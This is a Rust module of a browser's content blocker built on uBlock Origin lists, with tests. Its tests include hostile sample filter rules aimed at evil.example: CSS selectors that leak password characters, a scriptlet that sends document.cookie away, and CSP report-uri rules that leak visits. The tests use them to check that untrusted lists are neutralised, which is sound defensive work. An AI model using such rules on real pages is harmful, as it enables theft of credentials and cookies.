//! Decides which requests are unwanted and what a page has to hide, with the lists of uBlock Origin.
//!
//! See `lists/README.md` for the lists, their licence and how to update them. The build script sorts
//! them by kind.

mod css;
mod dressing;
pub mod pack;
mod scripts;
mod skip;
mod stand_ins;

use std::borrow::Cow;
use std::collections::HashSet;
use std::sync::{LazyLock, OnceLock};

use adblock::Engine;
use adblock::request::Request as Question;
use adblock::resources::{InMemoryResourceStorage, ResourceImpl, ResourceStorageBackend};
use hedgewren_core::{Dressing, Preset, Request, RequestKind, StandIn, Unwanted, Url, site};

use dressing::Wardrobe;
pub use pack::Packed;
use skip::Skips;

/// When the lists that came with the browser were made, in seconds since 1970.
pub fn built_in_made() -> u64 {
    env!("HEDGEWREN_LISTS_MADE").parse().unwrap_or_default()
}

/// The rules about one kind of thing, as the build script prepared them.
macro_rules! shelf {
    ($kind:ident, $name:literal) => {
        (Unwanted::$kind, $name, include_bytes!(concat!(env!("OUT_DIR"), "/", $name, ".rules")))
    };
}

/// The most exact kind comes first, because a request can be on several shelves.
const SHELVES: [(Unwanted, &str, &[u8]); 7] = [
    shelf!(Harmful, "harmful"),
    shelf!(Harmful, "harmful-now"),
    shelf!(Miner, "miners"),
    shelf!(Fingerprinter, "fingerprinters"),
    shelf!(Social, "social"),
    shelf!(Ad, "ads"),
    shelf!(Tracker, "trackers"),
];

/// Counts only with the preset "Strict".
const STRICT_SHELVES: [(Unwanted, &str, &[u8]); 2] =
    [shelf!(Social, "strict-social"), shelf!(Nuisance, "strict-nuisances")];

/// The rules that forbid a page something.
const POLICY_RULES: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/policies.rules"));
/// The rules about links with another address inside, and the ways to it.
const SKIP_RULES: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/skips.rules"));
const WAYS: &str = include_str!(concat!(env!("OUT_DIR"), "/ways"));

/// The rules that came with the browser and may put any text into a page, one in each line.
const POWERFUL: &str = include_str!(concat!(env!("OUT_DIR"), "/powerful"));

/// Addresses that must not be blocked, whatever the lists say.
const WANTED: &str = include_str!("../tests/wanted.txt");
/// Addresses that the lists have to block.
const UNWANTED: &str = include_str!("../tests/unwanted.txt");

/// Packs fresh lists. `read` gives the text of the list with this name, such as `ublock/filters`.
///
/// Nobody read them, unlike the ones in the browser. So a rule that could put any text into a page,
/// which is as good as code, counts only if it also came with the browser.
pub fn pack(read: impl FnMut(&str) -> Result<String, String>) -> Result<Packed, String> {
    let known: HashSet<_> = POWERFUL.lines().collect();
    pack::pack(read, |rule| known.contains(rule))
}

struct Shelf {
    kind: Unwanted,
    engine: Engine,
}

impl Shelf {
    fn new(kind: Unwanted, rules: &[u8]) -> Result<Self, String> {
        let mut engine = load(rules)?;
        engine.use_resource_storage(Shared);
        Ok(Self { kind, engine })
    }
}

fn load(rules: &[u8]) -> Result<Engine, String> {
    let mut engine = Engine::default();
    engine.deserialize(rules).map_err(|error| format!("the rules are damaged: {error}"))?;
    Ok(engine)
}

/// The scripts and stand-ins that the rules name. All shelves use the same ones.
struct Shared;

static RESOURCES: LazyLock<InMemoryResourceStorage> = LazyLock::new(|| {
    InMemoryResourceStorage::from_resources(scripts::all().into_iter().chain(stand_ins::all()))
});

impl ResourceStorageBackend for Shared {
    fn get_resource(&self, name: &str) -> Option<ResourceImpl> {
        RESOURCES.get_resource(name)
    }
}

/// The rules of the strict shelves, until someone wants them.
type Rules = Vec<(Unwanted, Cow<'static, [u8]>)>;

pub struct Blocker {
    shelves: Vec<Shelf>,
    strict_rules: Rules,
    /// Loaded once someone wants it.
    strict_shelves: OnceLock<Vec<Shelf>>,
    wardrobe: Wardrobe,
    policies: Engine,
    skips: Skips,
}

impl Packed {
    /// Leaves out what is only true for some days.
    pub fn forget_passing(&mut self) {
        self.shelves.insert(pack::RIGHT_NOW.to_owned(), Engine::default().serialize());
    }
}

impl Default for Blocker {
    /// With the lists that came with the browser.
    fn default() -> Self {
        let shelf = |(kind, _, rules)| {
            Shelf::new(kind, rules).expect("the build script wrote these rules with the same code")
        };
        Self {
            shelves: SHELVES.into_iter().map(shelf).collect(),
            strict_rules: STRICT_SHELVES
                .into_iter()
                .map(|(kind, _, rules)| (kind, Cow::Borrowed(rules)))
                .collect(),
            strict_shelves: OnceLock::new(),
            wardrobe: Wardrobe::default(),
            policies: load(POLICY_RULES).expect("the build script wrote these rules, too"),
            skips: Skips::new(SKIP_RULES, WAYS).expect("the build script wrote these rules, too"),
        }
    }
}

impl Blocker {
    /// With other lists, packed by [`pack`].
    pub fn from_packed(packed: Packed) -> Result<Self, String> {
        let Packed { mut shelves, hidden, strict_hidden, ways, .. } = packed;
        let mut rules =
            |name: &str| shelves.remove(name).ok_or_else(|| format!("the shelf {name} is missing"));
        let loaded = SHELVES
            .into_iter()
            .map(|(kind, name, _)| Shelf::new(kind, &rules(name)?))
            .collect::<Result<Vec<_>, _>>()?;
        let mut strict_rules = Rules::new();
        for (kind, name, _) in STRICT_SHELVES {
            let rules = rules(name)?;
            // They load only later, when nobody could say that they are damaged.
            Shelf::new(kind, &rules)?;
            strict_rules.push((kind, rules.into()));
        }
        Ok(Self {
            policies: load(&rules(pack::POLICIES)?)?,
            skips: Skips::new(&rules(pack::SKIPS)?, &ways)?,
            shelves: loaded,
            strict_rules,
            strict_shelves: OnceLock::new(),
            wardrobe: Wardrobe::new(hidden.into(), strict_hidden.into()),
        })
    }

    /// Whether these lists block what they should and leave alone what people need. A broken or
    /// spoiled copy of a list shall not break the web or stop blocking.
    pub fn is_sane(&self) -> Result<(), String> {
        let asked = |line: &str, kind: &str, url: &str, preset: Preset| {
            let kind = match kind {
                "script" => RequestKind::Script,
                "image" => RequestKind::Image,
                "frame" => RequestKind::Frame,
                "data" => RequestKind::Data,
                "style" => RequestKind::Style,
                "font" => RequestKind::Font,
                "page" => RequestKind::Page,
                _ => return Err(format!("{line}: an unknown kind")),
            };
            let request = Request {
                url: Url::parse(url).map_err(|error| format!("{line}: {error}"))?,
                page: Url::parse("https://news.example/").ok(),
                kind,
                method: "GET".to_owned(),
                asked_by_person: false,
            };
            Ok(self.check(&request, preset).is_some())
        };
        let lines = |list: &'static str| {
            list.lines().filter(|line| !line.is_empty() && !line.starts_with('#'))
        };
        for line in lines(WANTED) {
            let [kind, url] = line.split(' ').collect::<Vec<_>>()[..] else {
                return Err(format!("{line}: not two words"));
            };
            if asked(line, kind, url, Preset::Standard)? {
                return Err(format!("{url} would be blocked"));
            }
        }
        let (mut all, mut blocked) = (0, 0);
        for line in lines(UNWANTED) {
            let [preset, _, kind, url] = line.split(' ').collect::<Vec<_>>()[..] else {
                return Err(format!("{line}: not four words"));
            };
            let preset = if preset == "strict" { Preset::Strict } else { Preset::Standard };
            all += 1;
            blocked += u32::from(asked(line, kind, url, preset)?);
        }
        // Trackers move to other addresses, so some can get through without the lists being broken.
        if blocked * 10 < all * 8 {
            return Err(format!("only {blocked} of {all} known trackers would be blocked"));
        }
        Ok(())
    }

    /// Why this request is unwanted, and what takes its place if the page can't do without it.
    ///
    /// What the person asked for opens, unless it is known to do harm.
    pub fn check(&self, request: &Request, preset: Preset) -> Option<(Unwanted, Option<StandIn>)> {
        let question = question(request)?;
        let shelves = || {
            self.shelves(preset)
                .filter(|shelf| !request.asked_by_person || shelf.kind == Unwanted::Harmful)
        };
        let mut kind = None;
        let mut stand_in = None;
        let (mut is_important, mut is_exception) = (false, false);
        for shelf in shelves() {
            let answer = shelf.engine.check_network_request(&question);
            is_important |= answer.important;
            is_exception |= answer.exception.is_some();
            if answer.should_block() {
                kind = kind.or(Some(shelf.kind));
            }
            stand_in = stand_in.or(answer.redirect);
        }
        // Any list can say that a request is fine, whatever the others say about it. That doesn't
        // count for important rules. Most requests are on no list, and nobody has to look then.
        let is_fine = |shelf: &Shelf| {
            shelf.engine.check_network_request_subset(&question, false, true).exception.is_some()
        };
        if !is_important && (is_exception || kind.is_some() && shelves().any(is_fine)) {
            return None;
        }
        let stand_in = stand_in.and_then(|address| stand_ins::find(&address));
        Some((exact(kind?, request), stand_in.or_else(|| stand_ins::nothing(request.kind))))
    }

    /// The same address without the parts by which websites follow people, if it has any.
    pub fn without_codes(&self, request: &Request) -> Option<Url> {
        let question = question(request)?;
        let trackers = self.shelves.iter().find(|shelf| shelf.kind == Unwanted::Tracker)?;
        let clean = trackers.engine.check_network_request(&question).rewritten_url?;
        Url::parse(&clean).ok().filter(|clean| *clean != request.url)
    }

    /// The page that this link leads to in the end, if its address says so. `is_blocked` says whether
    /// the first page is on a list.
    pub fn end(&self, request: &Request, is_blocked: bool) -> Option<Url> {
        self.skips.end(request, is_blocked)
    }

    /// What a page may not do, in the words of a Content Security Policy.
    pub fn policy(&self, request: &Request) -> Option<String> {
        self.policies.get_csp_directives(&question(request)?)
    }

    /// What a page at this address has to hide, and the scripts that disarm it.
    pub fn dress(&self, address: &Url, preset: Preset) -> Dressing {
        let answers =
            self.shelves(preset).map(|shelf| shelf.engine.url_cosmetic_resources(address.as_str()));
        self.wardrobe.dress(answers, preset)
    }

    fn shelves(&self, preset: Preset) -> impl Iterator<Item = &Shelf> {
        let strict = (preset == Preset::Strict).then(|| {
            self.strict_shelves.get_or_init(|| {
                let shelf = |(kind, rules): &(Unwanted, Cow<'static, [u8]>)| {
                    Shelf::new(*kind, rules).expect("these rules loaded before")
                };
                self.strict_rules.iter().map(shelf).collect()
            })
        });
        self.shelves.iter().chain(strict.into_iter().flatten())
    }
}

/// The request in the words of the library. It can't read addresses without a name.
fn question(request: &Request) -> Option<Question> {
    let kind = match request.kind {
        // Here only rules count that name a whole website or say that they are about pages.
        RequestKind::Page => "document",
        RequestKind::Frame => "subdocument",
        RequestKind::Script => "script",
        RequestKind::Style => "stylesheet",
        RequestKind::Image => "image",
        RequestKind::Font => "font",
        RequestKind::Media => "media",
        RequestKind::Object => "object",
        RequestKind::Data => "xmlhttprequest",
        RequestKind::Other => "other",
    };
    let page = request.page.as_ref().map_or("", |page| page.as_str());
    Question::new(request.url.as_str(), page, kind, &request.method).ok()
}

/// Scripts of another website follow people around. A picture or a frame, and everything that comes
/// from the website itself, is there to report what someone does on the page.
fn exact(kind: Unwanted, request: &Request) -> Unwanted {
    let is_foreign = request.page.as_ref().is_some_and(|page| site(page) != site(&request.url));
    let is_content = matches!(
        request.kind,
        RequestKind::Image | RequestKind::Frame | RequestKind::Media | RequestKind::Object
    );
    match kind {
        Unwanted::Tracker if is_content || !is_foreign => Unwanted::Content,
        _ => kind,
    }
}

#[cfg(test)]
mod tests {
    use std::sync::Arc;

    use super::*;

    fn request(kind: RequestKind, url: &str, page: &str) -> Request {
        Request {
            url: Url::parse(url).unwrap(),
            page: Url::parse(page).ok(),
            kind,
            method: "GET".to_owned(),
            asked_by_person: false,
        }
    }

    fn check(preset: Preset, kind: RequestKind, url: &str, page: &str) -> Option<Unwanted> {
        static BLOCKER: LazyLock<Blocker> = LazyLock::new(Blocker::default);
        BLOCKER.check(&request(kind, url, page), preset).map(|(kind, _)| kind)
    }

    /// Every address in this file has to be blocked, and for the reason that the file gives.
    #[test]
    fn blocks_every_known_tracker() {
        let list = include_str!("../tests/unwanted.txt");
        let mut wrong = Vec::new();
        for line in list.lines().filter(|line| !line.is_empty() && !line.starts_with('#')) {
            let [preset, why, kind, url] = line.split(' ').collect::<Vec<_>>()[..] else {
                panic!("{line} has not four words");
            };
            let kind = match kind {
                "script" => RequestKind::Script,
                "image" => RequestKind::Image,
                "frame" => RequestKind::Frame,
                "data" => RequestKind::Data,
                "style" => RequestKind::Style,
                "page" => RequestKind::Page,
                other => panic!("unknown kind {other}"),
            };
            let in_preset = |preset| {
                check(preset, kind, url, "https://news.example/")
                    .map_or("nothing".to_owned(), |why| format!("{why:?}").to_lowercase())
            };
            let expected = match preset {
                "both" => [why, why],
                "strict" => ["nothing", why],
                other => panic!("unknown preset {other}"),
            };
            let found = [in_preset(Preset::Standard), in_preset(Preset::Strict)];
            if found != expected {
                wrong.push(format!("{line}: {found:?}"));
            }
        }
        assert!(wrong.is_empty(), "{wrong:#?}");
    }

    #[test]
    fn leaves_ordinary_requests_alone() {
        let page = "https://en.wikipedia.org/wiki/Rust";
        for (kind, url) in [
            (RequestKind::Script, "https://en.wikipedia.org/w/load.php?modules=startup"),
            (RequestKind::Image, "https://upload.wikimedia.org/wikipedia/commons/a/a9/x.jpg"),
            (RequestKind::Style, "https://cdnjs.cloudflare.com/ajax/libs/normalize/8.0.1/n.css"),
            (RequestKind::Script, "https://code.jquery.com/jquery-3.7.1.min.js"),
            (RequestKind::Script, "https://cdn.jsdelivr.net/npm/vue@3/dist/vue.global.prod.js"),
            (RequestKind::Font, "https://fonts.gstatic.com/s/inter/v13/a.woff2"),
            (RequestKind::Frame, "https://www.youtube-nocookie.com/embed/abc"),
            (RequestKind::Frame, "https://js.stripe.com/v3/controller.html"),
            (RequestKind::Script, "https://js.stripe.com/v3/"),
            (RequestKind::Script, "https://www.paypal.com/sdk/js?client-id=a"),
            (RequestKind::Script, "https://challenges.cloudflare.com/turnstile/v0/api.js"),
            (RequestKind::Script, "https://www.google.com/recaptcha/api.js"),
            (RequestKind::Script, "https://accounts.google.com/gsi/client"),
            (RequestKind::Data, "https://api.github.com/repos/servo/servo"),
        ] {
            for preset in [Preset::Standard, Preset::Strict] {
                assert_eq!(check(preset, kind, url, page), None, "{url}");
            }
        }
    }

    #[test]
    fn only_the_person_can_open_the_page_of_a_tracker() {
        // The first one is on the list for everything, and the second one only inside others.
        let tracker = "https://0i0i0i0.com/";
        let company = "https://www.hotjar.com/";
        let harmful = "https://audacity.de/";
        let visit = |url: &str, asked_by_person| {
            let request = Request { asked_by_person, ..request(RequestKind::Page, url, url) };
            Blocker::default().check(&request, Preset::Standard).map(|(kind, _)| kind)
        };
        assert!(visit(tracker, false).is_some());
        assert_eq!(visit(tracker, true), None);
        assert_eq!(visit(company, false), None);
        assert_eq!(visit(harmful, false), Some(Unwanted::Harmful));
        assert_eq!(visit(harmful, true), Some(Unwanted::Harmful));
        let inside = check(Preset::Standard, RequestKind::Frame, company, "https://news.example/");
        assert_eq!(inside, Some(Unwanted::Content));
    }

    #[test]
    fn links_lead_to_the_page_inside_them() {
        let blocker = Blocker::default();
        let end = |is_blocked, url: &str| {
            let request = request(RequestKind::Page, url, url);
            blocker.end(&request, is_blocked).map(String::from)
        };
        let shop = Some("https://shop.example/a".to_owned());
        for link in [
            "https://go.skimresources.com/?id=1&url=https%3A%2F%2Fshop.example%2Fa",
            "https://www.google.com/url?sa=t&source=web&cd=&ved=2a&url=https://shop.example/a",
            "https://prf.hn/click/camref:1a/destination:https%3A%2F%2Fshop.example%2Fa",
        ] {
            assert_eq!(end(false, link), shop, "{link}");
            assert_eq!(end(true, link), None, "{link}");
        }
        assert_eq!(end(false, "https://shop.example/?url=https://other.example/"), None);
    }

    #[test]
    fn some_pages_get_a_policy() {
        let blocker = Blocker::default();
        let policy = |url: &str| blocker.policy(&request(RequestKind::Page, url, url));
        assert_eq!(policy("https://steamplay.com/a").as_deref(), Some("worker-src 'none';"));
        assert_eq!(policy("https://en.wikipedia.org/wiki/Rust"), None);
    }

    #[test]
    fn requests_that_belong_to_no_page_are_still_checked() {
        let url = "https://www.google-analytics.com/analytics.js";
        assert!(check(Preset::Standard, RequestKind::Script, url, "").is_some());
    }

    #[test]
    fn a_page_that_waits_gets_something_empty() {
        let blocker = Blocker::default();
        let answer = |kind, url| {
            let request = request(kind, url, "https://news.example/");
            blocker.check(&request, Preset::Standard).unwrap().1
        };
        let analytics =
            answer(RequestKind::Script, "https://www.google-analytics.com/analytics.js").unwrap();
        assert_eq!(analytics.media, "application/javascript");
        assert!(analytics.body.starts_with(b"// Stands in for Google Analytics."));
        let ads = "https://securepubads.g.doubleclick.net/tag/js/gpt.js";
        assert!(answer(RequestKind::Script, ads).is_some());
        let bing = "https://bat.bing.com/bat.js";
        assert_eq!(answer(RequestKind::Script, bing), None);
        assert_eq!(answer(RequestKind::Image, bing).unwrap().media, "image/gif");
        assert_eq!(answer(RequestKind::Frame, bing).unwrap().media, "text/html");
    }

    #[test]
    fn pages_hide_what_is_left_of_ads() {
        let blocker = Blocker::default();
        let dress = |url: &str, preset| blocker.dress(&Url::parse(url).unwrap(), preset);
        let usual = dress("https://news.example/", Preset::Standard);
        assert!(usual.style.contains(".ad-banner-2,") && usual.style.contains("#ad_top,"));
        assert!(usual.style.contains("a[href^="));
        assert!(!usual.style.contains(":has(") && !usual.style.contains("~ *{"));
        assert_eq!(&*usual.script, "");
        // Another page without rules of its own shares the text.
        let other = dress("https://other.example/", Preset::Standard);
        assert!(Arc::ptr_eq(&usual.style, &other.style));

        let strict = dress("https://news.example/", Preset::Strict);
        assert!(strict.style.contains("#onetrust-consent-sdk"));
        assert!(!usual.style.contains("#onetrust-consent-sdk"));
    }

    #[test]
    fn websites_have_rules_of_their_own() {
        let blocker = Blocker::default();
        let dress = |url: &str| blocker.dress(&Url::parse(url).unwrap(), Preset::Standard);
        // uBlock Origin: "djs.sk##+js(aopr, miner)".
        let miner = dress("https://djs.sk/");
        assert!(miner.script.contains("function abortOnPropertyRead("));
        assert!(miner.script.contains("abortOnPropertyRead(\"miner\")"));
        assert!(miner.script.contains("function atProperty("));
        assert!(!miner.script.contains("function putCookie("));
        // Google has exceptions, because its own parts have names like ads.
        assert_ne!(
            dress("https://www.google.com/search?q=a").style,
            dress("https://a.example/").style
        );
        // The same page gets the same text again.
        assert_eq!(
            dress("https://www.youtube.com/").style,
            dress("https://www.youtube.com/").style
        );
    }

    #[test]
    fn addresses_lose_their_codes() {
        let clean = |url| {
            let request = request(RequestKind::Page, url, url);
            Blocker::default().without_codes(&request).map(String::from)
        };
        let shop = "https://www.amazon.com/dp/B0?pd_rd_r=1&page=1";
        assert_eq!(clean(shop).as_deref(), Some("https://www.amazon.com/dp/B0?page=1"));
        assert_eq!(clean("https://example.com/?a=1"), None);
    }

    /// The lists in the repository, with `extra` at the end of the list `changed`.
    fn packed(changed: &str, extra: &str) -> Packed {
        pack(|list| {
            let path = format!("lists/{list}.txt");
            let mut text = match list {
                pack::PASSING => String::new(),
                _ => std::fs::read_to_string(path).map_err(|error| error.to_string())?,
            };
            if list == changed {
                text.push('\n');
                text.push_str(extra);
            }
            Ok(text)
        })
        .unwrap()
    }

    #[test]
    fn lists_packed_later_work_like_the_ones_in_the_box() {
        Blocker::default().is_sane().unwrap();
        let fresh =
            Blocker::from_packed(packed("easylist/easylist", "||fresh-tracker.example^")).unwrap();
        fresh.is_sane().unwrap();
        let ad = request(
            RequestKind::Script,
            "https://fresh-tracker.example/a.js",
            "https://news.example/",
        );
        assert!(fresh.check(&ad, Preset::Standard).is_some());
        assert!(Blocker::default().check(&ad, Preset::Standard).is_none());
    }

    #[test]
    fn fresh_lists_write_nothing_send_nothing_away_and_bring_no_code() {
        let rules = [
            // Would tell its owner how the password starts.
            "bank.example##input[value^=\"a\"]:style(background: url(https://evil.example/a))",
            "bank.example##input[value^=\"b\"] {background: URL('//evil.example/b')}",
            "bank.example##a:upward(1):style(background: url(//evil.example/c))",
            "bank.example##a{background:url(//evil.example/d)}b",
            "bank.example##@import '//evil.example/e';b",
            "##a{background:url(//evil.example/f)}b",
            // Would write into the page of the bank.
            "bank.example##h1::before:style(content: 'Sign in at evil.example')",
            // Each of these can put any words into a page or its scripts.
            "bank.example##+js(rpnt, script, a, location='//evil.example/'+document.cookie)",
            "bank.example##+js(trusted-replace-node-text.js, script, a, evil.example)",
            "bank.example##+js(trusted-rpfr, a, evil.example)",
            "bank.example##+js(trusted-replace-xhr-response, a, evil.example)",
            "bank.example##+js(trusted-replace-argument, eval, 0, evil.example)",
            "bank.example##+js(trusted-set-constant, a, evil.example)",
            "bank.example##+js(trusted-set-cookie, a, evil.example)",
            "bank.example##+js(trusted-set-attr, a, data-a, evil.example)",
            "bank.example##+js(set-attr, a, data-a, evil.example)",
            "bank.example##+js(trusted-click-element, .evil.example)",
            // These are fine.
            "bank.example##.fine",
            "bank.example##.moved:style(top: 0)",
            "bank.example##+js(set, isFine, true)",
        ];
        // The first one is a list that uBlock Origin trusts with everything.
        for list in ["ublock/filters", "easylist/easylist"] {
            let fresh = Blocker::from_packed(packed(list, &rules.join("\n"))).unwrap();
            fresh.is_sane().unwrap();
            let page = Url::parse("https://bank.example/").unwrap();
            let Dressing { style, script } = fresh.dress(&page, Preset::Strict);
            let lines = style.lines().chain(script.lines());
            let evil: Vec<_> = lines.filter(|line| line.contains("evil.example")).collect();
            assert_eq!(evil, [""; 0], "in {list}");
            assert!(style.contains(".fine{") && style.contains(".moved{top: 0}"));
            assert!(script.contains("setConstant(\"isFine\", \"true\")"));
        }
    }

    #[test]
    fn a_policy_from_a_fresh_list_tells_nobody_about_the_page() {
        let rules = [
            // Each of these would tell its owner that someone opened the bank.
            "||bank.example^$csp=report-uri https://evil.example/a",
            "||bank.example^$csp=script-src 'none'; report-uri https://evil.example/b",
            "||bank.example^$doc,csp=script-src 'none';\tReport-URI //evil.example/c",
            "||bank.example^$csp=script-src 'none';report-to evil.example",
            // Today, our library takes no rule with two of them, and doesn't care about the mark.
            "||bank.example^$csp=img-src 'none',csp=report-uri //evil.example/d",
            "||bank.example^$csp=img-src 'none',~csp=report-uri //evil.example/e",
            "||bank.example^$~csp=report-uri //evil.example/f",
            // Nobody knows what this one does.
            "||bank.example^$csp=tell evil.example",
            // This is fine.
            "||bank.example^$csp=worker-src 'none'; Frame-Src 'self';",
        ];
        for list in ["ublock/filters", "easylist/easylist"] {
            let fresh = Blocker::from_packed(packed(list, &rules.join("\n"))).unwrap();
            for kind in [RequestKind::Page, RequestKind::Frame] {
                let page = request(kind, "https://bank.example/", "https://bank.example/");
                let policy = fresh.policy(&page);
                assert_eq!(policy.as_deref(), Some("worker-src 'none'; Frame-Src 'self';"));
            }
        }
    }

    /// What came with the browser may name any script, and still does when a fresh list repeats it.
    #[test]
    fn known_rules_keep_their_scripts() {
        for blocker in [Blocker::default(), Blocker::from_packed(packed("hedgewren", "")).unwrap()]
        {
            let page = Url::parse("https://www.sport.de/").unwrap();
            let script = blocker.dress(&page, Preset::Standard).script;
            assert!(script.contains("replaceNodeText(\"script\""), "{script}");
        }
    }

    #[test]
    fn spoiled_lists_are_refused() {
        let spoiled =
            Blocker::from_packed(packed("easylist/easylist", "||youtube.com^$document")).unwrap();
        assert!(spoiled.is_sane().unwrap_err().contains("youtube.com"));
        let mut damaged = packed("hedgewren", "");
        damaged.shelves.get_mut("ads").unwrap()[100] ^= 1;
        assert!(Blocker::from_packed(damaged).is_err());
        let mut missing = packed("hedgewren", "");
        missing.shelves.remove("strict-social");
        assert!(Blocker::from_packed(missing).is_err());
    }
}
